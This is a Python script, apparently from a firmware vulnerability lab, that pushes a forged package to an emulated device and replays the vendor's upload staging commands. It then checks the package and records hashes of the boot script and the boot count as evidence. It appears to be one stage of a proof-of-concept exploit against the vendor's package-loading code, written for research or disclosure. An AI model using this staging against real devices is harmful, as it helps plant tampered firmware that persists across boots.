#!/usr/bin/env python3
"""stage.py <run_dir> <poc.tar.gz> <evidence_dir>

The lab could not complete the web login (see README), so the forged package is handed to the
emulated device the way the vendor's own upload code leaves it. The file travels over the lab
operator channel; the guest lines below are the vendor's system() calls and library copies from
load_package_proc_stage1 (0x14761a..0x147632) and load_package_proc_stage2 (0x147ac8..0x147b56)
of the vendor firmware:
    mkdir -p /backup/apps/upgrade                ; write upload -> /backup/apps/upgrade/package.tar.gz
    tar -zxf /backup/apps/upgrade/package.tar.gz <name>.ldf -C /tmp
    unlink(/backup/apps/upgrade/package.tar.gz)  ; cp /tmp/<name>.ldf -> /backup/apps/package.ldf
"""
import hashlib, json, socket, sys, time

run, poc, ev = sys.argv[1], sys.argv[2], sys.argv[3]
info = json.load(open(run + '/vm.json'))
blob = open(poc, 'rb').read()
out = open(ev + '/stage.log', 'w')


def log(s):
    print(s.rstrip('\n'))
    out.write(s)
    out.flush()


s = socket.create_connection(('127.0.0.1', info['portctl']), timeout=5)
s.settimeout(180)
s.sendall(b'head -c %d > /tmp/upload.bin; echo "PUSH rc=$?"\n' % len(blob))
time.sleep(1)
s.sendall(blob)
buf = b''
while b'PUSH rc=' not in buf:
    buf += s.recv(65536)
log('[guest] ' + buf.decode('latin1').strip())
cmd = ('sha256sum /tmp/upload.bin /flash/etc/rc.start; '
       'echo "--- vendor staging commands (load_package_proc_stage1/stage2) ---"; '
       'mkdir -p /backup/apps/upgrade && cp /tmp/upload.bin /backup/apps/upgrade/package.tar.gz && echo "stage1: /backup/apps/upgrade/package.tar.gz written"; '
       'tar -zxf /backup/apps/upgrade/package.tar.gz snrpkgark.ldf -C /tmp && rm -f /backup/apps/upgrade/package.tar.gz && cp /tmp/snrpkgark.ldf /backup/apps/package.ldf && echo "stage2: snrpkgark.ldf extracted to /backup/apps/package.ldf"; '
       'sync; ls -l /backup/apps/package.ldf; sha256sum /backup/apps/package.ldf; '
       '/flash/apps/checkldf /backup/apps/package.ldf; echo "checkldf rc=$?"; '
       'echo "rc.start BEFORE: $(sha256sum < /flash/etc/rc.start)"; '
       'echo "bootcount: $(cat /backup/bootcount)"; echo "STAGE rc=$?"\n')
s.sendall(cmd.encode())
buf = b''
while b'STAGE rc=' not in buf:
    buf += s.recv(65536)
s.close()
log('[guest] ' + buf.decode('latin1').replace('\r\n', '\n').strip())
log('[host ] poc.tar.gz sha256 ' + hashlib.sha256(blob).hexdigest())
